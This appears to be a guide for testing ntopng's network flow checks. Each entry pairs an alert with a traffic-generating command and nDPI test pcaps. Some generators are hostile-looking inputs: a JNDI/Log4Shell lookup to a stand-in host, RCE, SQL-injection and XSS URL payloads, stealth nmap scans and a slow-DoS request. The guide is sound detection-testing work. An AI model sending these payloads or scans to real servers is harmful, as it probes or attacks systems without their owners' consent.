**Generate it:** from a local host to any remote web server: `curl -s -H 'User-Agent: ${jndi:ldap://x.example/a}' http://<remote_ip>/ -o /dev/null`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/log4j-webapp-exploit.pcap` or `dotenv.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Possible Exploit"; seconds.

## Probing Attempt (`ndpi_probing_attempt`)

**Condition:** TCP connection refused with no data (SYN answered by RST, SYN then RST, or a lone RST reply), or SSH/TLS probing (one-direction traffic, no HASSH/SNI).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_probing_attempt"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host scan a closed port of a remote host: `nmap -sS -p 1-200 <remote_ip>` or `nc -zv <remote_ip> 9` (the server must answer with RST). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Probing Attempt"; at flow end (about a minute).

## Punicody IDN (`ndpi_punicody_idn`)

**Condition:** a hostname containing `xn--` (DNS, SNI, HTTP host).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_punicody_idn"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host: `dig xn--bcher-kva.example` (or `nslookup xn--80ak6aa92e.com`). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/punycode-idn.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Punicody IDN"; seconds.

## Risky ASN (`ndpi_risky_asn`)

**Condition:** flow carries risk `NDPI_RISKY_ASN`. Neither nDPI nor ntopng sets it (placeholder), so it can only come from a ZMQ exporter. Cannot be triggered from a packet interface.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_risky_asn"]' -d 'enabled=true'
```
No parameters.

**Generate it:** not reproducible with traffic from the monitored host; no nDPI test pcap sets this risk.

**Check:** Alerts > Explorer > Flow, alert "Risky ASN"; not expected to appear.

## Risky Domain (`ndpi_risky_domain`)

**Condition:** hostname matches the nDPI risky-domain list, or a DNS reply without error for a name flagged as DGA.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_risky_domain"]' -d 'enabled=true'
```
No parameters.

**Generate it:** the list content depends on the nDPI build; with a list loaded, from a local host `dig <listed_domain>`. Reliable option: pcap `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns_exfiltration.pcap` or `tk.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Risky Domain"; seconds.

## Slow DoS (`ndpi_slow_dos`)

**Condition:** SYN to SYN-ACK or SYN-ACK to ACK over 1.5 s; TLS ClientHello over 3 s after the handshake ACK; HTTP request without response 3 s after the handshake ACK.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_slow_dos"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host to a remote web server: `(printf 'GET / HTTP/1.1\r\nHost: x\r\n'; sleep 5; printf '\r\n') | nc <remote_ip> 80` (request line sent, no end of headers, no response for 3+ s). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/slowloris.pcap` or `slowdos.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Slow DoS"; a few seconds after the delay.

## SMB Insecure Vers (`ndpi_smb_insecure_version`)

**Condition:** SMBv1 message other than the Trans command.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_smb_insecure_version"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host to an SMB server accepting SMB1: `smbclient -L //<remote_ip> -N --option='client min protocol=NT1' --option='client max protocol=NT1'`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/smbv1.pcap`.

**Check:** Alerts > Explorer > Flow, alert "SMB Insecure Vers"; seconds.

## Obsolete SSH Client Version or Cipher (`ndpi_ssh_obsolete_client`)

**Condition:** client banner older than the nDPI minimum (OpenSSH below 10.0.0, etc.) or client offering `arcfour*`, `3des-cbc`, `blowfish-cbc`, `cast128-cbc`.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_ssh_obsolete_client"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host (any OpenSSH below 10.0 triggers it by version; this works on any build that still has the cipher): `ssh -c 3des-cbc -o Ciphers=+3des-cbc user@<remote_ip>`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/ssh_obsolete_arcfour256.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Obsolete SSH Client Version or Cipher"; at the SSH handshake (seconds).

## Obsolete SSH Server Version or Cipher (`ndpi_ssh_obsolete_server`)

**Condition:** server banner older than the nDPI minimum (OpenSSH below 10.0.0, etc.) or server offering one of the obsolete ciphers.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_ssh_obsolete_server"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host connect to any SSH server whose OpenSSH is older than 10.0 (most servers today): `ssh -v user@<remote_ip>` (the banner is enough, even if login fails). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/fp_tcp_freebsd15.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Obsolete SSH Server Version or Cipher"; at the SSH handshake (seconds).

## Susp. DGA Domain name (`ndpi_suspicious_dga_domain`)

**Condition:** nDPI heuristic flags a hostname as machine-generated (consonant-heavy, few vowels, repeated characters).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_suspicious_dga_domain"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host query a random-looking name: `dig xjkqwzpvbnmtrfgh.com` (also `nslookup qzxwvbnkrtplmhgd.net`). Not guaranteed on every name (heuristic); if it does not fire use the pcap `/home/biscosi/nDPI/tests/cfgs/default/pcap/Emotet_infection_url_dga_positive.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Susp. DGA Domain name"; seconds.

## Susp. Entropy (`ndpi_suspicious_entropy`)

**Condition:** payload entropy of 4.941 or more in the first packets of a non-TLS flow, or in ICMP payload (extra conditions apply when the protocol was identified by DPI).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_suspicious_entropy"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host send random bytes: ICMP `hping3 --icmp -d 200 --file /dev/urandom <remote_ip> -c 3` (a repeated `ping -p` pattern is too regular), or UDP on an unknown port `head -c 300 /dev/urandom | nc -u -w1 <remote_ip> 9999`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/icmp-tunnel.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Susp. Entropy"; seconds.

# Trigger guide: flow checks, batch flow5

## Setup

Run from a host whose traffic ntopng monitors. `TARGET` is a remote host/IP (not the monitored host itself), `LOCALIF` the capture interface.
```bash
NTOP=http://localhost:3000; NTOP_USER=...; NTOP_PASS=...   # set outside this file
# disable every flow check first (list keys with get/checks/config.lua?check_subdir=flow), e.g. with toggle/checks/batch.lua and enabled=false
```

## TCP Issues (`ndpi_tcp_issues`)

**Condition:** nDPI sets the TCP issues risk: NULL scan (no flags), XMAS scan (FIN+PSH+URG), FIN scan (client packet with only FIN), or a refused connection (SYN answered by RST with no data, SYN then RST from client, or server only replying with a RST). TCP only.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tcp_issues"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** From the monitored host: `nmap -sN -p 80,443 TARGET` (NULL), `nmap -sX -p 80,443 TARGET` (XMAS), `nmap -sF -p 80,443 TARGET` (FIN; needs root). Refused connection: `nc -zv TARGET 1` (a closed port that answers RST), repeat a few times. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/tcp_scan.pcapng` or `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`, replayed with `tcpreplay -i LOCALIF <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts > Explorer > Flow, alert name "TCP Issues" ; allow until the flows end (idle timeout, up to about a minute or two).

## TLS ALPN/SNI Mismatch (`ndpi_tls_alpn_sni_mismatch`)

**Condition:** TLS Client Hello without SNI, version >= TLS 1.1, not WebRTC, with an ALPN value starting with `h`.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_alpn_sni_mismatch"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `openssl s_client -connect TARGET:443 -noservername -alpn h2 </dev/null` (TARGET must speak TLS; the Client Hello alone is enough). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/encrypted_sni.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "TLS ALPN/SNI Mismatch" ; right after the handshake.

## TLS Cert Validity Too Long (`ndpi_tls_cert_validity_too_long`)

**Condition:** Server certificate seen in clear, notBefore after 1 Sep 2020 and validity longer than 398 days (34,387,200 s). Needs a Pro license.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_cert_validity_too_long"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Make a long certificate and serve it on another host (TLS 1.2 so the certificate is not encrypted): `openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 800 -subj /CN=test` then `openssl s_server -cert c.pem -key k.pem -tls1_2 -accept 4443` on the remote host, and from the monitored host `openssl s_client -connect REMOTE:4443 -tls1_2 -servername test </dev/null`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/tls_certificate_too_long.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "TLS Cert Validity Too Long" ; right after the handshake.

## TLS Cert About To Expire (`ndpi_tls_certificate_about_to_expire`)

**Condition:** Server certificate seen in clear, still valid, and current time later than notAfter minus 30 days (nDPI default).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_certificate_about_to_expire"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Same as the previous check with a short certificate: `openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 10 -subj /CN=test`, `openssl s_server -cert c.pem -key k.pem -tls1_2 -accept 4443` on the remote host, then `openssl s_client -connect REMOTE:4443 -tls1_2 </dev/null` from the monitored host. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/anyconnect-vpn.pcap` or `/home/biscosi/nDPI/tests/cfgs/default/pcap/tor.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "TLS Cert About To Expire" ; right after the handshake.

## TLS Fatal Alert (`ndpi_tls_fatal_alert`)

**Condition:** Clear (unencrypted) TLS/DTLS alert record with level 2 (fatal). Needs a Pro license.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_fatal_alert"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Force a handshake failure in TLS 1.2: `openssl s_client -connect TARGET:443 -tls1_2 -cipher 'ECDHE-RSA-AES128-SHA' -no_tls1_3 </dev/null` against a server that refuses that cipher (it answers with a handshake_failure alert), or connect with `-tls1_1` to a server that rejects it (protocol_version alert). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/tls_alert.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "TLS Fatal Alert" ; right after the alert.

## Missing SNI TLS Extn (`ndpi_tls_missing_sni`)

**Condition:** TLS Client Hello without server name, TLS >= 1.1, not WebRTC (also set by the QUIC dissector).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_missing_sni"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `openssl s_client -connect TARGET:443 -noservername </dev/null`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/anyconnect-vpn.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Missing SNI TLS Extn" ; right after the handshake.

## TLS (probably) Not Carrying HTTPS (`ndpi_tls_not_carrying_https`)

**Condition:** TLS version >= 1.2, not WebRTC, and the client advertises no ALPN.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_not_carrying_https"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `openssl s_client -connect TARGET:443 -servername example.com -tls1_2 </dev/null` (s_client sends no ALPN unless `-alpn` is given). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "TLS (probably) Not Carrying HTTPS" ; right after the handshake.

## Old TLS Version (`ndpi_tls_old_protocol_version`)

**Condition:** TLS Client Hello announcing a version lower than TLS 1.2 (SSL 3.0, TLS 1.0, 1.1). Needs Enterprise M.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_old_protocol_version"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `openssl s_client -connect TARGET:443 -tls1 </dev/null` (or `-tls1_1`); the server may refuse, the Client Hello is enough. Recent OpenSSL may need `-cipher 'DEFAULT@SECLEVEL=0'`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Old TLS Version" ; right after the Client Hello.

## TLS Susp. Extension (`ndpi_tls_suspicious_extension`)

**Condition:** TLS extension id > 59 not in nDPI's allowed list, extension longer than the packet, or unknown certificate alternative-name type. Needs a Pro license.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_suspicious_extension"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Not easy with standard tools (needs a custom TLS client). Use the pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/encrypted_sni.pcap` or `/home/biscosi/nDPI/tests/cfgs/default/pcap/tls-esni-fuzzed.pcap` (the second is not confirmed to trigger it).

**Check:** Alerts > Explorer > Flow, alert name "TLS Susp. Extension" ; right after the handshake.

## TLS Uncommon ALPN (`ndpi_tls_uncommon_alpn`)

**Condition:** An ALPN value in the handshake is not in nDPI's list of common ALPNs. Needs a Pro license.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_tls_uncommon_alpn"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `openssl s_client -connect TARGET:443 -alpn foo/1 </dev/null`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/sites.pcapng`.

**Check:** Alerts > Explorer > Flow, alert name "TLS Uncommon ALPN" ; right after the handshake.

## Unidirectional Flow (`ndpi_unidirectional_traffic`)

**Condition:** At flow end one direction has no packets (not multicast/broadcast, not NetFlow/sFlow/collectd, not UDP Syslog/mDNS/Sonos/RTP).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_unidirectional_traffic"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** UDP to a host that does not answer: `echo hi | nc -u -w1 TARGET 5555` (use a firewalled or silent target; a port-unreachable ICMP is not a reply packet in the flow). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/tls_1.2_unidirectional_client.pcapng` or `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Unidirectional Flow" ; raised when the flow ends (idle timeout, about a minute or more).

## Unsafe Protocol (`ndpi_unsafe_protocol`)

**Condition:** One of the first two detected protocols has an nDPI breed Unsafe, Potentially Dangerous or Dangerous.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_unsafe_protocol"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Open a plain FTP session: `curl -s ftp://TARGET/ -u anonymous:test -m 5` (or `nc TARGET 21`). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/ftp-start-tls.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Unsafe Protocol" ; right after protocol detection.

## Possible RCE (`ndpi_url_possible_rce_injection`)

**Condition:** Clear HTTP request whose URL has `<php>`, starts with `/shell?`, or has a query value matching nDPI RCE patterns.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_url_possible_rce_injection"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `curl -s 'http://TARGET/shell?cmd=id' -o /dev/null` (plain HTTP on port 80; any web server, 404 is fine). Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/WebattackRCE.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Possible RCE" ; right after the request.

## Possible SQL Inj (`ndpi_url_possible_sql_injection`)

**Condition:** Clear HTTP request with a query-string parameter that libinjection recognises as SQL injection.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_url_possible_sql_injection"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `curl -s "http://TARGET/?id=1%27%20OR%20%271%27%3D%271" -o /dev/null`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/WebattackSQLinj.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "Possible SQL Inj" ; right after the request.

## XSS Attack (`ndpi_url_possible_xss`)

**Condition:** Clear HTTP request with a query-string parameter that libinjection recognises as XSS.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_url_possible_xss"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** `curl -s "http://TARGET/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E" -o /dev/null`. Pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/WebattackXSS.pcap`.

**Check:** Alerts > Explorer > Flow, alert name "XSS Attack" ; right after the request.

## Blocked Flows (`nedge_blocked`)

**Condition:** nEdge only: protocol detected and the flow verdict is not pass (blocked by policy). Needs a Pro license; not shown on non-nEdge systems.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["nedge_blocked"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** On an nEdge system, add a policy or device rule that blocks a destination or application, then from a client behind nEdge run `curl -m 5 http://TARGET/`. No pcap option (needs the nEdge policy engine).

**Check:** Alerts > Explorer > Flow, alert name "Blocked Flows" (title as in the Behavioural Checks list); right after the flow is blocked.

## Policy Violation (`nedge_policy_violation`)

**Condition:** nEdge only: the flow is blocked with drop reason "flow size exceeded".

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["nedge_policy_violation"]' -d 'enabled=true'
```

**Generate it:** Not testable on a normal ntopng build (needs nEdge). On nEdge, set a small maximum flow size in the user/device policy, then from a LAN client run `curl -o /dev/null http://speedtest.example.com/100MB.bin`. Unverified.

**Check:** Alerts > Explorer > Flow, "Policy Violation"; at the next periodic update of the flow (seconds).

## Not Purged (`not_purged`)

**Condition:** Packet interface with idle purge, flow not idle but silent for more than 10 x flow max idle time.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["not_purged"]' -d 'enabled=true'
```

**Generate it:** It signals an internal bug and should not be reproducible with traffic. No recipe.

**Check:** Alerts > Explorer > Flow, "Not Purged" (alert type Internals).

## Periodicity Changed (`periodicity_changed`)

**Condition:** At protocol detection the new flow is already flagged periodic or aperiodic (needs Enterprise L and the traffic behaviour preference).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["periodicity_changed"]' -d 'enabled=true'
```

**Generate it:** From a local host open a new connection to the same service every 10 seconds for several minutes (so the flow creation interval is constant, stddev under 3 s):
```bash
for i in $(seq 1 40); do curl -s -o /dev/null https://example.com/; sleep 10; done
```
Then stop for a minute and resume with an irregular interval to get the aperiodic state.

**Check:** Alerts > Explorer > Flow, "Periodicity Changed", after the 3rd or later connection.

## Profinet Too Many Errors (`profinet_too_many_errors`)

**Condition:** ZMQ flow with OT info reaching 1 error (lowest threshold); fires when the counter crosses the threshold.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["profinet_too_many_errors"]' -d 'enabled=true'
```
Lowest threshold (hook config built from `default_value`, hook name `all`):
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=profinet_too_many_errors' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"operator":"gt","threshold":1}}}'
```

**Generate it:** Needs a flow collector that exports OT_INFO (nProbe), so replay the nDPI Profinet pcap through nProbe and collect it with ntopng:
`nprobe -i /home/biscosi/nDPI/tests/cfgs/default/pcap/profinet.pcap --zmq tcp://127.0.0.1:5556` and `ntopng -i tcp://127.0.0.1:5556`. Unverified: the pcap may not contain error responses.

**Check:** Alerts > Explorer > Flow, "Profinet Too Many Errors", when the flow is received.

## QoE Issues (`qoe_degraded`)

**Condition:** At flow end the QoE score is between 2 and 60.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["qoe_degraded"]' -d 'enabled=true'
```

**Generate it:** Degrade the link on the monitored host, run a download, then restore:
```bash
sudo tc qdisc add dev eth0 root netem delay 300ms loss 10%
curl -o /dev/null https://speed.hetzner.de/100MB.bin --max-time 30
sudo tc qdisc del dev eth0 root
```
Replace `eth0` with the monitored interface. The exact score depends on the QoE computation, so raise delay/loss if no alert appears.

**Check:** Alerts > Explorer > Flow, "QoE Issues", shortly after the flow ends (idle timeout, up to about a minute).

## Rare Destination (`rare_destination`)

**Condition:** Never fires: detection is a TODO in the code.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["rare_destination"]' -d 'enabled=true'
```

**Generate it:** Impossible, the alert branch is compiled out.

**Check:** No alert expected.

## Remote Access (`remote_access`)

**Condition:** Protocol category Remote Access, VPN or File Sharing, and the flow is not local-to-local.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["remote_access"]' -d 'enabled=true'
```

**Generate it:** From a local host open an SSH session to a remote server (nDPI classifies SSH as Remote Access): `ssh -o StrictHostKeyChecking=no user@remote.example.com` (the login does not need to succeed). The destination must not be a local network.
Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/ssh.pcap` (or `rdp.pcap`) with `tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`.

**Check:** Alerts > Explorer > Flow, "Remote Access", right after the protocol is detected (a few packets).

## Remote to Local Insecure Flow (`remote_to_local_insecure_flow`)

**Condition:** Remote client, local server, DPI-detected, TCP at least established, protocol breed Unsafe/Dangerous/Potentially Dangerous or category Malware/Banned Site.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["remote_to_local_insecure_flow"]' -d 'enabled=true'
```

**Generate it:** The client must be outside the local networks. From a remote machine (or a VPS) connect to a Telnet service on a local host: `nc -v <local_ip> 23` (run a listener first on the local host: `nc -l -p 23`) and type a few lines so the protocol is detected as Telnet (breed Unsafe).
